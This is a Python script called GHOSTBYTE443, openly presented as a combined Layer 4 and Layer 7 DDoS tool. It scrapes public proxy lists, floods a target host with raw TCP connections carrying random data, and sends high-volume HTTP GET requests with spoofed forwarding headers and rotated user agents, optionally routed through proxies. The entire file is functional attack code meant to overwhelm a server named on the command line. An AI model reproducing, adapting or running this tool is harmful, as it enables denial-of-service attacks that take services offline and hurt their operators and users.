# ============================================================
#  GHOSTBYTE443 - LAYER 4 + LAYER 7 DDoS TOOL (ALL-IN-ONE)
#  Proxy auto-scraper built-in | No blocking | Max RPS | Python 3.7+
#  Usage: python ghostbyte443.py <host> <port> <mode> <threads> <seconds>
#         mode: L4 | L7 | BOTH
# ============================================================
import sys, socket, ssl, random, threading, time, re, os, json
import urllib.request, urllib.error
from queue import Queue

# ---- Config ----
HOST        = sys.argv[1] if len(sys.argv) > 1 else "example.com"
PORT        = int(sys.argv[2]) if len(sys.argv) > 2 else 80
MODE        = (sys.argv[3] if len(sys.argv) > 3 else "L7").upper()   # L4 / L7 / BOTH
THREADS     = int(sys.argv[4]) if len(sys.argv) > 4 else 500
DURATION    = int(sys.argv[5]) if len(sys.argv) > 5 else 60
PROXY_SCRAPE = True    # auto-scrape fresh proxies
REQ_TIMEOUT = 4

PROXIES = []
STATS = {"req": 0, "ok": 0, "err": 0}
LOCK = threading.Lock()

# ---- Proxy auto-scraper (og built-in sources) ----
PROXY_SOURCES = [
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks4.txt",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/socks5.txt",
    "https://raw.githubusercontent.com/clarketm/proxy-list/master/proxy-list-raw.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks4.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/socks5.txt",
    "https://proxy-list.download/api/v1/get?type=http",
    "https://proxy-list.download/api/v1/get?type=socks4",
    "https://proxy-list.download/api/v1/get?type=socks5",
]

def scrape_proxies():
    global PROXIES
    found = set()
    for url in PROXY_SOURCES:
        try:
            req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0"})
            data = urllib.request.urlopen(req, timeout=8).read().decode("utf-8", "ignore")
            for line in data.splitlines():
                m = re.search(r"(\d{1,3}(?:\.\d{1,3}){3}):(\d{2,5})", line)
                if m:
                    found.add(f"{m.group(1)}:{m.group(2)}")
        except Exception:
            pass
    PROXIES = list(found)
    print(f"[+] Scraped {len(PROXIES)} proxies from {len(PROXY_SOURCES)} sources")

# ---- Helpers ----
def rand_ip():  return f"{random.randint(1,255)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}"
def rand_agent():
    return random.choice([
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
        "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        "Mozilla/5.0 (X11; Linux x86_64; rv:121.0) Gecko/20100101 Firefox/121.0",
        "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
        "Mozilla/5.0 (Android 13; Mobile; rv:121.0) Gecko/121.0 Firefox/121.0",
    ])
def rand_path():
    words = ["api","v1","v2","shop","cart","product","search","index","login","assets","img","data","json","blog","news","user","download","app","static","home"]
    return "/" + "/".join(random.choice(words) for _ in range(random.randint(1,3))) + f"?_={random.randint(1,999999)}"

def pick_proxy():
    if PROXIES and random.random() < 0.7:
        return random.choice(PROXIES)
    return None

# ---- LAYER 4 (TCP/SYN-style flood) ----
def l4_worker(stop):
    while not stop.is_set():
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(REQ_TIMEOUT)
            s.connect((HOST, PORT))
            payload = os.urandom(random.randint(512, 4096))
            s.sendall(payload)
            try: s.recv(1024)
            except Exception: pass
            s.close()
            with LOCK: STATS["req"] += 1; STATS["ok"] += 1
        except Exception:
            with LOCK: STATS["req"] += 1; STATS["err"] += 1

# ---- LAYER 7 (HTTP GET/POST flood, optional proxy) ----
def l7_worker(stop):
    while not stop.is_set():
        try:
            proxy = pick_proxy()
            path = rand_path()
            ua = rand_agent()
            xff = rand_ip()
            headers = (
                f"GET {path} HTTP/1.1\r\n"
                f"Host: {HOST}\r\n"
                f"User-Agent: {ua}\r\n"
                f"Accept: */*\r\n"
                f"X-Forwarded-For: {xff}\r\n"
                f"X-Real-IP: {rand_ip()}\r\n"
                f"Connection: keep-alive\r\n"
                f"Cache-Control: no-cache\r\n\r\n"
            ).encode()

            if proxy:
                ph, pp = proxy.split(":")
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(REQ_TIMEOUT)
                s.connect((ph, int(pp)))
                # CONNECT tunnel (works for HTTP target on any proxy type)
                s.sendall(f"CONNECT {HOST}:{PORT} HTTP/1.1\r\nHost: {HOST}:{PORT}\r\n\r\n".encode())
                resp = s.recv(1024)
                if b"200" not in resp:
                    s.close(); raise Exception("proxy fail")
                s.sendall(headers)
                try: s.recv(2048)
                except Exception: pass
                s.close()
            else:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(REQ_TIMEOUT)
                if PORT == 443:
                    ctx = ssl._create_unverified_context()
                    s = ctx.wrap_socket(s, server_hostname=HOST)
                s.connect((HOST, PORT))
                s.sendall(headers)
                try: s.recv(2048)
                except Exception: pass
                s.close()

            with LOCK: STATS["req"] += 1; STATS["ok"] += 1
        except Exception:
            with LOCK: STATS["req"] += 1; STATS["err"] += 1

# ---- Main ----
def main():
    print(f"""[GHOSTBYTE443] Target: {HOST}:{PORT} | Mode: {MODE} | Threads: {THREADS} | Time: {DURATION}s""")
    if PROXY_SCRAPE:
        scrape_proxies()

    stop = threading.Event()
    threads = []
    worker = l4_worker if MODE == "L4" else l7_worker

    if MODE == "BOTH":
        for i in range(THREADS):
            t = threading.Thread(target=l4_worker if i % 2 == 0 else l7_worker, args=(stop,), daemon=True)
            t.start(); threads.append(t)
    else:
        for _ in range(THREADS):
            t = threading.Thread(target=worker, args=(stop,), daemon=True)
            t.start(); threads.append(t)

    start = time.time()
    try:
        while time.time() - start < DURATION:
            time.sleep(1)
            with LOCK:
                print(f"[+] {int(time.time()-start)}s | req={STATS['req']} ok={STATS['ok']} err={STATS['err']} | RPS={STATS['req']//max(1,int(time.time()-start))}")
    except KeyboardInterrupt:
        print("\n[!] Stopping...")
    stop.set()
    print(f"[DONE] Total req={STATS['req']} ok={STATS['ok']} err={STATS['err']}")

if __name__ == "__main__":
    main()